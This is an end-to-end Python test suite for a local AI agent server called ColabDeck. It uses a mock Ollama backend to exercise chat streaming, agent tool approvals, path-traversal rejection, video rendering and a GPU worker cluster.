#!/usr/bin/env python3
"""End-to-end HTTP/SSE test suite for colab/colab_agent.py using stdlib only."""

from __future__ import annotations

import base64
import http.client
import io
import json
import os
import shutil
import socket
import sys
import tempfile
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
from unittest.mock import MagicMock, patch

from PIL import Image, ImageDraw

COLAB_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(COLAB_DIR))


def find_free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


class MockOllamaState:
    def __init__(self) -> None:
        self.lock = threading.Lock()
        self.models: List[str] = ["llama3.2:3b"]
        self.sizes: Dict[str, int] = {"llama3.2:3b": 2 * 1024 ** 3}
        self.unloaded: List[str] = []
        self.last_chat_payload: Optional[Dict[str, Any]] = None

    def add(self, name: str, size_bytes: int = 0) -> None:
        with self.lock:
            if name not in self.models:
                self.models.append(name)
            if size_bytes > 0:
                self.sizes[name] = size_bytes

    def remove(self, name: str) -> None:
        with self.lock:
            self.models = [m for m in self.models if m != name]
            self.sizes.pop(name, None)


def make_mock_ollama_handler(state: MockOllamaState):
    class MockOllamaHandler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

        def _send_json(self, code: int, payload: Dict[str, Any]) -> None:
            raw = json.dumps(payload).encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def _read_json(self) -> Dict[str, Any]:
            length = int(self.headers.get("Content-Length", "0") or "0")
            body = self.rfile.read(length) if length else b"{}"
            return json.loads(body.decode("utf-8"))

        def do_GET(self) -> None:
            if self.path == "/api/tags":
                with state.lock:
                    models = [
                        {"name": m, "model": m, "size": state.sizes.get(m, 0)}
                        for m in state.models
                    ]
                self._send_json(200, {"models": models})
                return
            if self.path == "/api/ps":
                with state.lock:
                    loaded = [{"name": m, "model": m} for m in state.models[:1]]
                self._send_json(200, {"models": loaded})
                return
            self._send_json(404, {"error": "not found"})

        def do_DELETE(self) -> None:
            if self.path == "/api/delete":
                payload = self._read_json()
                state.remove(str(payload.get("name", "")))
                self._send_json(200, {"status": "deleted"})
                return
            self._send_json(404, {"error": "not found"})

        def do_POST(self) -> None:
            payload = self._read_json()
            if self.path == "/api/pull":
                name = str(payload.get("name", "qwen2.5:7b"))
                self.send_response(200)
                self.send_header("Content-Type", "application/x-ndjson")
                self.end_headers()
                if name == "missing-model:latest":
                    self.wfile.write((json.dumps({"error": "pull model manifest: file does not exist"}) + "\n").encode("utf-8"))
                    self.wfile.flush()
                    return
                if name == "slow-dedup:latest":
                    self.wfile.write((json.dumps({"status": "pulling layer", "completed": 10, "total": 100}) + "\n").encode("utf-8"))
                    self.wfile.flush()
                    time.sleep(0.35)
                steps = [
                    {"status": "pulling manifest", "completed": 0, "total": 100},
                    {"status": "pulling layer", "completed": 50, "total": 100},
                    {"status": "success", "completed": 100, "total": 100},
                ]
                for step in steps:
                    self.wfile.write((json.dumps(step) + "\n").encode("utf-8"))
                    self.wfile.flush()
                state.add(name)
                return

            if self.path == "/api/generate":
                if payload.get("keep_alive") == 0:
                    with state.lock:
                        state.unloaded.append(str(payload.get("model", "")))
                self._send_json(200, {"done": True})
                return

            if self.path == "/api/chat":
                with state.lock:
                    state.last_chat_payload = payload
                if payload.get("stream", False):
                    self.send_response(200)
                    self.send_header("Content-Type", "application/x-ndjson")
                    self.end_headers()
                    chunks = [
                        {"message": {"role": "assistant", "content": "<think>خطوة تحليل</think>"}, "done": False},
                        {"message": {"role": "assistant", "content": "مرحباً "}, "done": False},
                        {
                            "message": {"role": "assistant", "content": "من ColabDeck!"},
                            "done": True,
                            "eval_count": 20,
                            "eval_duration": 500_000_000,
                        },
                    ]
                    mode = payload.get("model")
                    if mode in ("test-eof", "test-malformed", "test-invalid"):
                        self.wfile.write(b'{"message":{"content":"partial"},"done":false}\n')
                        if mode == "test-malformed":
                            self.wfile.write(b'broken\n{"done":true}\n')
                        if mode == "test-invalid":
                            self.wfile.write(b'{"done":"false"}\n')
                        return
                    for ch in chunks:
                        self.wfile.write((json.dumps(ch, ensure_ascii=False) + "\n").encode("utf-8"))
                        self.wfile.flush()
                    return
                self._send_json(
                    200,
                    {
                        "message": {"role": "assistant", "content": "OpenAI compat reply"},
                        "prompt_eval_count": 8,
                        "eval_count": 4,
                        "done": True,
                    },
                )
                return

            self._send_json(404, {"error": "not found"})

    return MockOllamaHandler


def parse_sse_events(raw_body: str) -> List[Dict[str, Any]]:
    events: List[Dict[str, Any]] = []
    for line in raw_body.splitlines():
        line = line.strip()
        if not line.startswith("data:"):
            continue
        data = line[5:].strip()
        if data == "[DONE]":
            continue
        events.append(json.loads(data))
    return events


def make_test_png_base64() -> str:
    img = Image.new("RGB", (240, 180), (24, 34, 60))
    draw = ImageDraw.Draw(img)
    draw.rectangle((0, 110, 240, 180), fill=(48, 86, 92))
    draw.ellipse((70, 36, 170, 136), fill=(240, 160, 70))
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return base64.b64encode(buf.getvalue()).decode("ascii")


class ColabAgentEndToEndTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.token = "test-secret-token-12345"
        cls.media_dir = Path(tempfile.mkdtemp(prefix="colabdeck_test_media_"))
        cls.workspace_dir = Path(tempfile.mkdtemp(prefix="colabdeck_test_ws_"))
        cls.addClassCleanup(shutil.rmtree, cls.media_dir, ignore_errors=True)
        cls.addClassCleanup(shutil.rmtree, cls.workspace_dir, ignore_errors=True)
        cls.ollama_state = MockOllamaState()
        cls.ollama_port = find_free_port()
        cls.ollama_server = ThreadingHTTPServer(
            ("127.0.0.1", cls.ollama_port),
            make_mock_ollama_handler(cls.ollama_state),
        )
        cls.ollama_thread = threading.Thread(target=cls.ollama_server.serve_forever, daemon=True)
        cls.ollama_thread.start()
        cls.addClassCleanup(cls.ollama_server.server_close)
        cls.addClassCleanup(cls.ollama_server.shutdown)
        # Probe the actual loopback connection, not a response mock. A blocked socket
        # is an environment limitation, not a successful E2E run.
        try:
            with socket.create_connection(("127.0.0.1", cls.ollama_port), timeout=2):
                pass
        except PermissionError as exc:
            if getattr(exc, "winerror", None) == 10013:
                raise unittest.SkipTest("Windows environment denies loopback connections (WinError 10013)") from exc
            raise

        os.environ["COLABDECK_TOKEN"] = cls.token
        os.environ["COLABDECK_OLLAMA_URL"] = f"http://127.0.0.1:{cls.ollama_port}"
        os.environ["COLABDECK_MEDIA_DIR"] = str(cls.media_dir)
        os.environ["COLABDECK_WORKSPACE_DIR"] = str(cls.workspace_dir)
        os.environ["COLABDECK_TEST_MODE"] = "1"

        import importlib
        import uvicorn
        import colab_agent

        cls.agent_mod = importlib.reload(colab_agent)
        cls.agent_port = find_free_port()
        config = uvicorn.Config(
            cls.agent_mod.app,
            host="127.0.0.1",
            port=cls.agent_port,
            log_level="error",
        )
        cls.uvicorn_server = uvicorn.Server(config)
        cls.agent_thread = threading.Thread(target=cls.uvicorn_server.run, daemon=True)
        cls.agent_thread.start()
        cls.addClassCleanup(cls._stop_agent)

        last_error = None
        for _ in range(50):
            try:
                status_code, _ = cls._request("GET", "/", auth=False)
                if status_code == 200:
                    return
                last_error = RuntimeError(f"Unexpected readiness HTTP status: {status_code}")
            except OSError as exc:
                last_error = exc
            time.sleep(0.05)
        raise RuntimeError("ColabDeck test server failed to start.") from last_error

    @classmethod
    def _stop_agent(cls) -> None:
        cls.uvicorn_server.should_exit = True
        cls.agent_thread.join(timeout=5)

    @classmethod
    def _request(
        cls,
        method: str,
        path: str,
        body: Optional[Dict[str, Any]] = None,
        auth: bool = True,
    ) -> Tuple[int, bytes]:
        conn = http.client.HTTPConnection("127.0.0.1", cls.agent_port, timeout=30)
        headers: Dict[str, str] = {}
        if auth:
            headers["Authorization"] = f"Bearer {cls.token}"
        raw_body = None
        if body is not None:
            raw_body = json.dumps(body).encode("utf-8")
            headers["Content-Type"] = "application/json"
        conn.request(method, path, body=raw_body, headers=headers)
        resp = conn.getresponse()
        data = resp.read()
        code = resp.status
        conn.close()
        return code, data

    def test_extensions_files_search(self):
        import zipfile
        m=self.agent_mod
        with tempfile.TemporaryDirectory() as d, patch.object(m,"WORKSPACE_DIR",Path(d)):
            (Path(d)/"a.py").write_text("def hello(): return 1\n")
            (Path(d)/"b.py").write_text("def hello(): return 2\n")
            def execute(tool,**args):
                return m._execute_tool(tool,args,None)[0]
            self.assertIn("hello",execute("file_outline",path="a.py"))
            self.assertIn("+def hello",execute("compare_files",left="a.py",right="b.py"))
            result=json.loads(execute("create_zip",paths=["a.py","b.py"]))
            with zipfile.ZipFile(Path(d)/result["path"]) as zipped:
                self.assertEqual(sorted(zipped.namelist()),["a.py","b.py"])
            self.assertTrue(m._tool_failed("create_zip",execute("create_zip",paths=["../escape"])))
            with patch.object(m,"_is_public_url",return_value=False):
                self.assertTrue(m._tool_failed("wiki_search",execute("wiki_search",query="test")))
            with patch.object(m,"_is_public_url",return_value=True),patch.object(m.urllib.request,"build_opener") as factory:
                response=factory.return_value.open.return_value.__enter__.return_value
                response.geturl.return_value="https://ar.wikipedia.org/w/api.php"
                response.read.return_value=json.dumps({"query":{"search":[{"title":"مصر","pageid":1}]}}).encode()
                self.assertIn("ar.wikipedia.org",execute("wiki_search",query="مصر",language="ar"))
            self.assertTrue({"wiki_search","create_zip","generate_image","transcribe_audio"}<=m.APPROVAL_REQUIRED_TOOLS)

    def test_extensions_studio(self):
        import io,wave
        m=self.agent_mod
        route="/api/studio/jobs"
        self.assertEqual(self._request("POST",route,{"model_id":"sdxl-base","prompt":"sky"},False)[0],401)
        self.assertEqual(self._request("POST",route,{"model_id":"whisper-base","audio_base64":"bad"})[0],422)
        self.assertEqual(self._request("POST",route,{"model_id":"sdxl-base","prompt":"sky"})[0],409)
        wav=io.BytesIO()
        with wave.open(wav,"wb") as f:
            f.setparams((1,2,16000,0,"NONE",""))
            f.writeframes(bytes(32000))
        self.assertEqual(len(m._pcm_samples(wav.getvalue())),16000)
        for model,params,output in [("sdxl-base",{"prompt":"sky"},base64.b64decode(make_test_png_base64())),
                                   ("whisper-base",{"audio_base64":base64.b64encode(wav.getvalue()).decode()},"مرحباً".encode())]:
            with patch.object(m,"_studio_infer",return_value=output):
                m.STATE.installed_video_models.add(model)
                try:
                    code,response=self._request("POST",route,dict(model_id=model,**params))
                    self.assertEqual(code,200,response)
                    jid=json.loads(response)["job_id"]
                    for _ in range(150):
                        job=json.loads(self._request("GET","/api/jobs/"+jid)[1])
                        if job["status"] in ("completed","failed"):
                            break
                        time.sleep(.02)
                    self.assertEqual(job["status"],"completed",job)
                    self.assertEqual(self._request("GET",job["media_url"])[1],output)
                finally:
                    m.STATE.installed_video_models.discard(model)

    def test_ecc_command_deadline(self):
        m = self.agent_mod
        with tempfile.TemporaryDirectory() as d, patch.object(m, "WORKSPACE_DIR", Path(d)), \
                patch.object(m.os, "killpg", wraps=m.os.killpg) as terminate:
            output, _ = m._execute_tool("run_command", {"command": "sleep 5", "timeout_sec": 1}, None)
            self.assertTrue(output.startswith("exit=timeout"))
            terminate.assert_called_once()
            self.assertEqual(terminate.call_args.args[1], m.signal.SIGKILL)

    def test_ecc_preflight_and_approval(self):
        m = self.agent_mod
        req = m.AgentRunRequest(goal="test workflow", model="local", mode="team",
                                require_approval=False, max_steps=10)
        rid = "agent_ecc_preflight"
        def call(name, **args):
            return json.dumps(dict(tool=name, args=args))
        write = call("write_file", path="sample.txt", content="after")
        responses = ["plan", write, call("list_files"), write,
                     call("read_file", path="sample.txt"), write,
                     call("run_command", command="grep -qx after sample.txt"),
                     "summary", json.dumps({"accepted": True, "reason": "Verified the file content"})]
        with tempfile.TemporaryDirectory() as d, patch.object(m, "WORKSPACE_DIR", Path(d)), \
                patch.object(m, "TEST_MODE", False), patch.object(m, "_agent_inference", side_effect=responses), \
                patch.object(m, "_request_approval", return_value=(True, "")) as approval, \
                patch.dict(m.STATE.agent_runs, {rid: {"steps": [], "status": "queued"}}), \
                patch.object(m.STATE, "save_agent_runs"):
            path = Path(d) / "sample.txt"
            path.write_text("before")
            m._run_agent_workflow(rid, req)
            run = m.STATE.agent_runs[rid]
            self.assertEqual(run["status"], "completed", run.get("error"))
            self.assertEqual(sum(s["status"] == "blocked" for s in run["steps"]), 2)
            self.assertEqual([c.args[1] for c in approval.call_args_list], ["write_file", "run_command"])
            self.assertEqual(path.read_text(), "after")
            self.assertTrue(m._ecc_guard(rid, req, "write_file", {"path": "sample.txt"}))
            req.auto_ecc_guardrails = False
            self.assertIsNone(m._ecc_guard(rid, req, "write_file", {"path": "sample.txt"}))
            self.assertIn("conventions", m._ecc_prompts(False, "keep conventions")["worker"])
            self.assertNotIn("ECC Worker", m._ecc_prompts(False, "rules")["worker"])

    def test_ecc_skills_and_import(self):
        m=self.agent_mod
        ids={"ecc_tdd_dev","ecc_security_review","ecc_video_pipeline"}
        skills=json.loads(self._request("GET","/api/skills")[1])["skills"]
        self.assertEqual({x["id"] for x in skills if x["builtin"]},
                         ids|{"coder","director_25d","researcher","github_publisher"})
        for item in skills:
            self.assertTrue(m.SKILL_ID_RE.fullmatch(item["id"]))
            self.assertTrue(set(item["recommended_tools"])<=m.TOOL_DESCRIPTIONS.keys())
        for skill in ids:
            self.assertEqual(self._request("DELETE","/api/skills/"+skill)[0],400)
            self.assertEqual(self._request("POST","/api/skills",dict(id=skill,name="override",instructions="invalid"))[0],400)
        markdown="---\nname: local-check\ndescription: Check only\n---\nRead files.\n"
        status,data=self._request("POST","/api/skills/import",{"markdown":markdown})
        self.assertEqual(status,200)
        self.assertEqual(json.loads(data)["skill"]["instructions"],"Read files.")
        self.assertEqual(self._request("DELETE","/api/skills/local-check")[0],200)

    def test_ecc_team_rules_and_prompt_evidence(self):
        m=self.agent_mod
        self.assertEqual(m.AgentRunRequest(goal="ok",model="example").max_steps,6)
        self.assertEqual(self._request("POST","/api/agent/run",dict(goal="test",model="local",max_steps=81))[0],422)
        self.assertEqual(m.AgentRunRequest(goal="test",model="local",max_steps=40).max_steps,40)
        self.assertEqual(m.AgentRunRequest(goal="test",model="local",execution_mode="deep").max_steps,40)
        self.assertEqual(m.AgentRunRequest(goal="test",model="local",execution_mode="deep",max_steps=12).max_steps,12)
        with tempfile.TemporaryDirectory() as d, patch.object(m,"WORKSPACE_DIR",Path(d)):
            (Path(d)/"AGENTS.md").write_text("A"*3000+"OMITTED")
            self.assertEqual(m._project_rules(),"A"*3000)
            (Path(d)/"PROJECT_RULES.md").write_text("Specific rules")
            self.assertEqual(m._project_rules(),"Specific rules")
            with patch.object(m,"_project_rules",wraps=m._project_rules) as reader:
                status,data=self._request("POST","/api/agent/run",dict(goal="test rules",model="local",mode="team",enabled_tools=[]))
                self.assertEqual(status,200)
                rid=json.loads(data)["run_id"]
                for _ in range(120):
                    run=json.loads(self._request("GET","/api/agent/runs/"+rid)[1])
                    if run["status"]=="completed":
                        break
                    time.sleep(.02)
                self.assertEqual(run["status"],"completed")
                self.assertTrue(reader.called)
            # Also exercise the actual three-stage path without using real inference or a live model.
            req=m.AgentRunRequest(goal="test rules",model="local",mode="team",require_approval=False)
            with patch.object(m,"TEST_MODE",False), patch.object(m,"_agent_inference",side_effect=["plan","summary","review"]) as llm:
                m._run_agent_workflow(rid,req)
                self.assertEqual(llm.call_count,3)
                for call in llm.call_args_list:
                    system=call.args[2][0]["content"]
                    self.assertIn("Specific rules",system)
                    self.assertIn("ECC",system)
                self.assertTrue(req.require_approval)
            (Path(d)/"PROJECT_RULES.md").unlink()
            (Path(d)/"PROJECT_RULES.md").symlink_to(Path(__file__).resolve())
            self.assertEqual(m._project_rules(),"A"*3000)

    def test_ecc_timeout_and_read(self):
        m=self.agent_mod
        self.assertEqual(m._command_timeout({}),30)
        self.assertEqual(m._command_timeout({"timeout_sec":4000}),180)
        self.assertEqual(m._command_timeout({"timeout_sec":0}),1)
        with tempfile.TemporaryDirectory() as d, patch.object(m,"WORKSPACE_DIR",Path(d)):
            (Path(d)/"long.txt").write_text("سطر\n"*20000+"آخر سطر")
            result,_=m._execute_tool("read_file",dict(path="long.txt",start_line=20001,end_line=20001),None)
            self.assertEqual(result,"20001: آخر سطر")
            out,_=m._execute_tool("run_command",dict(command="printf verified",timeout_sec=2),None)
            self.assertIn("exit=0",out)
            self.assertIn("verified",out)

    def test_development_http_approvals_review_and_export(self):
        m = self.agent_mod
        base = {"branch":"dev","sha":"b"*40,"date":"2026"}
        steps = iter([
            {"tasks":["Fix function"]},
            {"tool":"read_file","args":{"path":"sum.py"}},
            {"tool":"patch_file","args":{"path":"sum.py","old_text":"a-b","new_text":"a+b",
                                       "sha256":m.agent_core.sha(b"def add(a,b): return a-b\n")}},
            {"tool":"task_done","args":{"summary":"addition corrected"}},
            {"accepted":True,"summary":"Diff and syntax reviewed"}
        ])
        def copy(directory, base, token):
            p=directory/"source"
            p.mkdir(exist_ok=True)
            if not (p/"sum.py").exists():
                (p/"sum.py").write_text("def add(a,b): return a-b\n")
            return p
        with patch.object(m.agent_core,"discover",return_value=base), patch.object(m.agent_core,"checkout",side_effect=copy), \
             patch.object(m,"_agent_inference",side_effect=lambda *args:json.dumps(next(steps))), \
             patch.object(m,"_github_api_request",side_effect=AssertionError("No live GitHub calls")):
            req=dict(goal="Fix addition",model="local",max_steps=2,github_token="test-token-not-real")
            self.assertEqual(self._request("POST","/api/agent/develop",dict(req,build_log="warning: no errors"))[0],422)
            req["build_log"]="private-ci-noise\nsum.py:1:19: error: wrong operation"
            code,data=self._request("POST","/api/agent/develop",req)
            self.assertEqual(code,200,data)
            rid=json.loads(data)["run_id"]
            url="/api/agent/runs/"+rid
            seen=[]
            resumed=False
            for _ in range(200):
                status,raw=self._request("GET",url)
                self.assertNotIn(req["github_token"].encode(),raw)
                run=json.loads(raw)
                if run["status"]=="completed":
                    break
                if run["status"]=="paused":
                    self.assertFalse(resumed,run)
                    if rid in m._DEVELOPING:
                        time.sleep(.02)
                        continue
                    self.assertEqual(self._request("POST",url+"/resume",{})[0],200)
                    resumed=True
                if run["status"]=="awaiting_approval":
                    pending=run["pending_action"]
                    if pending["tool"] not in seen:
                        seen.append(pending["tool"])
                        self.assertEqual(self._request("POST",url+"/approve",dict(approved=True))[0],409)
                        self.assertEqual(self._request("POST",url+"/approve",dict(approved=True,action_id=pending["action_id"]))[0],200)
                time.sleep(.025)
            self.assertEqual(run["status"],"completed",run)
            self.assertTrue(resumed)
            self.assertNotIn("private-ci-noise", m.AGENT_RUNS_FILE.read_text())
            self.assertTrue(any(step["tool"]=="analyze_build_log" for step in run["steps"]))
            self.assertEqual(seen,["git_clone","approve_plan","patch_file","accept_patch"])
            self.assertIn(b"+def add(a,b): return a+b",self._request("GET",url+"/patch")[1])
            preview=json.loads(self._request("GET",url+"/build-preview")[1])
            self.assertEqual(preview["files"],["sum.py"])
            post=dict(approve_push=True,approve_build=False,nonce=preview["nonce"],
                      digest=preview["digest"],github_token="dummy")
            self.assertEqual(self._request("POST",url+"/publish-build",post)[0],403)
            post.update(approve_build=True,nonce="invalid")
            self.assertEqual(self._request("POST",url+"/publish-build",post)[0],409)
            self.assertNotIn(req["github_token"],m.AGENT_RUNS_FILE.read_text())

    def test_mobile_gemini_agent_round_trip(self) -> None:
        code, data = self._request("POST", "/api/agent/mobile-run", {
            "goal": "Review files", "model": "gemini:gemini-test", "mode": "single",
            "enabled_tools": ["list_files"], "require_approval": False,
        })
        self.assertEqual(code, 200)
        path = "/api/agent/runs/" + json.loads(data)["run_id"]

        def wait_for(state, previous=None):
            for _ in range(150):
                run = json.loads(self._request("GET", path)[1])
                if run["status"] == state and (not previous or (run.get("pending_action") or {}).get("action_id") != previous):
                    return run
                time.sleep(0.02)
            self.fail("Agent did not reach " + state)

        first = wait_for("awaiting_approval")["pending_action"]
        self.assertEqual(first["tool"], "gemini_request")
        self.assertEqual(first["args"]["model"], "gemini-test")
        self.assertNotIn(self.token, first["args"]["messages"])
        approve = path + "/approve"
        self.assertEqual(self._request("POST", approve, {"approved": True})[0], 409)
        packet = {"approved": True, "action_id": first["action_id"],
                  "note": json.dumps({"tool": "list_files", "args": {}})}
        self.assertEqual(self._request("POST", approve, packet)[0], 200)
        second = wait_for("awaiting_approval", first["action_id"])["pending_action"]
        self.assertIn("Tool result (list_files)", second["args"]["messages"])
        self.assertEqual(self._request("POST", approve, packet)[0], 409)
        self.assertEqual(self._request("POST", approve, {"approved": True,
            "action_id": second["action_id"], "note": "reviewed"})[0], 200)
        self.assertEqual(wait_for("completed")["final_answer"], "reviewed")

    def test_mobile_agent_cancellation_and_nonconsent(self) -> None:
        code, _ = self._request("POST", "/api/agent/mobile-run", {"goal": "test", "model": "gemini:../url"})
        self.assertEqual(code, 400)
        for cancel in [True, False]:
            code, raw = self._request("POST", "/api/agent/mobile-run",
                {"goal": "Test nonconsent", "model": "gemini:gemini-test", "enabled_tools": []})
            self.assertEqual(code, 200)
            path = "/api/agent/runs/" + json.loads(raw)["run_id"]
            for _ in range(100):
                pending = json.loads(self._request("GET", path)[1]).get("pending_action")
                if pending:
                    break
                time.sleep(0.02)
            self.assertTrue(pending)
            endpoint = "/cancel" if cancel else "/approve"
            self.assertEqual(self._request("POST", path + endpoint,
                {"action_id": pending["action_id"], "approved": False})[0], 200)
            for _ in range(100):
                run = json.loads(self._request("GET", path)[1])
                if run["status"] in ["failed", "cancelled"]:
                    break
                time.sleep(0.02)
            self.assertEqual(run["status"], "cancelled" if cancel else "failed")
            self.assertIsNone(run.get("final_answer"))

    def test_gpu_policy(self):
        m = self.agent_mod
        gb = 1024**3
        free = [14*gb, 13*gb]
        self.assertEqual(m.film_devices(free, 8.2, 180), ("parallel", [0,1]))
        self.assertEqual(m.film_devices(free, 16, 180), ("balanced", [0,1]))
        self.assertEqual(m.film_devices(free[::-1], 8.2, 1), ("single", [1]))
        self.assertEqual(m.film_devices([gb, 9*gb], 16, 3), ("offload", [1]))
        with self.assertRaises(RuntimeError):
            m.film_devices([], 8, 3)
        cues = [str(i) for i in range(350)]
        prompts = m.film_prompts(cues, 900)
        self.assertEqual(len(prompts), 180)
        self.assertEqual(" ".join(prompts), " ".join(cues))
        self.assertEqual(m.film_prompts(["a"], 15), ["a"]*3)

    def test_two_workers_order_and_failure(self):
        m = self.agent_mod
        second_finished = threading.Event()
        def first(i, text):
            self.assertTrue(second_finished.wait(3))
            return [Image.new("RGB",(2,2),"red")]
        def second(i, text):
            second_finished.set()
            return [Image.new("RGB",(2,2),"blue")]
        buf = io.BytesIO()
        m.write_scenes(buf,[first,second],["1","2","3"],7,(2,2),lambda:False,lambda *a:None)
        red, blue = bytes([255,0,0])*4, bytes([0,0,255])*4
        self.assertEqual(buf.getvalue(),red*2+blue*2+red*3)
        self.assertEqual(list(m.ordered_scenes([first],["a"],lambda:True)),[])
        def fail(i, text):
            raise RuntimeError("GPU failed")
        with self.assertRaisesRegex(RuntimeError,"GPU failed"):
            list(m.ordered_scenes([fail, second],["a","b"],lambda:False))

    @unittest.skipUnless(shutil.which("ffmpeg") and shutil.which("ffprobe"), "Requires FFmpeg")
    def test_ai_film_with_mock_devices_and_real_mux(self):
        m = self.agent_mod
        torch = MagicMock()
        torch.cuda.device_count.return_value = 2
        torch.cuda.mem_get_info.return_value = (14 << 30, 15 << 30)
        def factory(torch, model, device, mode, placement, stopped):
            return lambda i, text: [Image.new("RGB",(16,9),["red","blue"][device])]
        key = "job_mock_scene"
        with patch.dict(sys.modules, {"torch": torch}), patch.object(m,"film_worker",side_effect=factory), \
                patch.object(m,"unload_all_ollama_models"), patch.object(m,"unload_video_pipelines"):
            with m.STATE.lock:
                m.STATE.jobs[key] = dict(status="running",model_id="script-3d",job_id=key)
            req = m.ScriptFilm(engine="wan21-1.3b",script="scene one scene two",seconds=10)
            m.render_film(key,req,m.film_plan(req))
            job = m.STATE.jobs.pop(key)
            self.assertEqual(job["status"],"completed",job)
            self.assertEqual(job["scenes_written"],2)
            self.assertEqual(job["scenes_per_gpu"],{"0":1,"1":1})
            self.assertEqual(job["planned_gpu_ids"],[0,1])
            self.assertFalse(m.STATE.film_active)
            self.assertFalse(m.GPU_LOCK.locked())
            path = m.MEDIA_DIR / (job["media_id"]+".mp4")
            pixels = m.subprocess.check_output(["ffmpeg","-v","error","-i",str(path),"-vf","fps=1,scale=1:1",
                                               "-pix_fmt","rgb24","-f","rawvideo","-"])
            self.assertEqual(len(pixels),30)
            self.assertGreater(pixels[0],200)
            self.assertGreater(pixels[17],200)

    def test_placement_and_evidence(self):
        mod = self.agent_mod
        torch = MagicMock()
        torch.cuda.device_count.return_value = 2
        torch.cuda.mem_get_info.return_value = (12 << 30, 15 << 30)
        plan = mod.video_placement(torch)
        self.assertEqual(plan["device_map"], "balanced")
        self.assertEqual(plan["max_memory"], {0: 10752 << 20, 1: 10752 << 20})
        self.assertEqual(mod.video_placement(torch, 8), {})
        self.assertEqual(mod.video_placement(torch, 24), plan)
        torch.cuda.mem_get_info.side_effect = [(12 << 30, 15 << 30), (1 << 30, 15 << 30)]
        self.assertEqual(mod.video_placement(torch, 24), {})
        torch.cuda.device_count.return_value = 1
        self.assertEqual(mod.video_placement(torch), {})
        self.assertEqual(mod.video_gpu_ids(MagicMock(hf_device_map={"a":0,"b":"cuda:1","c":"cpu"})), [0,1])
        with patch.object(mod.subprocess, "run") as smi:
            smi.return_value.returncode = 0
            smi.return_value.stdout = "A, 11, /bin/ollama, 900\nB, 12, /bin/ollama, 300"
            self.assertFalse(mod.shared_ollama_memory({"A", "B"}))
            smi.return_value.stdout = "A, 11, /bin/ollama, 900\nB, 11, /bin/ollama, 300"
            self.assertTrue(mod.shared_ollama_memory({"A", "B"}))
            smi.return_value.returncode = 1
            self.assertIsNone(mod.shared_ollama_memory({"A", "B"}))

    def test_large_models(self):
        mod = self.agent_mod
        for key in ("qwen3-coder:30b","qwen2.5-coder:32b","dolphin-mixtral:8x7b","wan21-14b","cogvideox-5b"):
            self.assertEqual(mod.find_catalog_entry(key)["id"], key)
        self.assertEqual(mod._align_video_params("wan21-14b",512,320,32), (512,320,29))
        self.assertEqual(mod._align_video_params("cogvideox-5b",512,320,81), (720,480,49))

    def test_script_plan(self):
        mod = self.agent_mod
        script = " ".join(str(i) for i in range(1800))
        self.assertEqual(" ".join(mod.film_plan(mod.ScriptFilm(script=script,seconds=900))),script)
        for script in (" ", "نص "*6):
            self.assertEqual(self._request("POST","/api/video/long3d",{"script":script,"seconds":1})[0],422)
        self.assertIn(self._request("POST","/api/video/long3d",{"script":"test","seconds":2},auth=False)[0],(401,403))

    @unittest.skipUnless(shutil.which("ffmpeg") and shutil.which("ffprobe"), "Requires FFmpeg")
    def test_film_lifecycle(self):
        url = "/api/video/long3d"
        payload = {"script":"رحلة في الفضاء فوق المدينة","seconds":900}
        code, raw = self._request("POST",url,payload)
        self.assertEqual(code,200)
        key = json.loads(raw)["job_id"]
        self.assertEqual(self._request("POST",url,payload)[0],429)
        result = json.loads(self._request("POST",url+"/"+key+"/cancel")[1])
        self.assertEqual(result["status"],"cancelled")
        payload["seconds"] = 2
        key = json.loads(self._request("POST",url,payload)[1])["job_id"]
        for _ in range(100):
            job = json.loads(self._request("GET","/api/jobs/"+key)[1])
            if job["status"] != "running":
                break
            time.sleep(.1)
        self.assertEqual(job["status"],"completed",job)
        self.assertEqual(job["frames"],24)
        self.assertIn(b"ftyp", self._request("GET",job["media_url"])[1][:32])

    def test_rpc_cluster_lifecycle(self):
        m = self.agent_mod
        root = "/api/cluster"
        def call(method, suffix, payload=None, expected=200):
            code, raw = self._request(method, root+suffix, payload)
            self.assertEqual(code, expected, raw[:500])
            return json.loads(raw)
        def status():
            return call("GET", "/status")
        self.assertIn(self._request("GET", root+"/status", auth=False)[0], [401,403])
        compile(call("GET", "/worker-script")["source"], "worker", "exec")
        row = dict(name="worker", gpu_name="T4", vram_total_gb=16, vram_free_gb=14, rpc_addr="100.64.1.3:50052")
        start = dict(name="rpc-test", gguf_path="sample.gguf")
        call("POST", "/start", start, 400)
        call("POST", "/workers", dict(row, rpc_addr="8.8.8.8:50052"), 400)
        a = call("POST", "/workers", row)["worker_id"]
        self.assertEqual(a, call("POST", "/workers", row)["worker_id"])
        b = call("POST", "/workers", dict(row,rpc_addr="100.64.1.4:50052"))["worker_id"]
        self.addCleanup(m._workers.clear)
        self.addCleanup(m.stop_cluster)
        summary = status()
        self.assertEqual(summary["online_worker_count"], 2)
        self.assertAlmostEqual(summary["total_pooled_vram_gb"], (summary["coordinator_gpu"].get("vram_total_gb") or 0)+32)
        call("POST","/start",dict(start,worker_ids=[]),400)
        call("POST","/start",dict(start,hf_repo="owner/repo"),400)
        call("POST","/start",dict(name="test",hf_repo="owner/repo",hf_filename="../x.gguf"),400)
        self.assertEqual(call("POST", "/start", dict(start, worker_ids=[a], tensor_split="1,2"))["status"],"starting")
        for _ in range(50):
            if status()["status"] != "starting":
                break
            time.sleep(.02)
        self.assertEqual(status()["status"], "running",status())
        self.assertEqual(status()["worker_ids"], [a])
        self.assertEqual(status()["tensor_split"], "1,2")
        self.assertEqual(status()["active_model"], "distributed:rpc-test")
        self.assertIn("distributed:rpc-test",[x["id"] for x in m.get_catalog()["models"]])
        call("POST","/start",start,409)
        call("DELETE","/workers/"+a,expected=409)
        call("DELETE","/workers/"+b)
        call("POST","/workers/"+b+"/heartbeat",row,404)
        m._workers[a]["seen"] -= 30
        self.assertEqual(status()["status"], "degraded")
        self.assertIsNone(m._published_cluster())
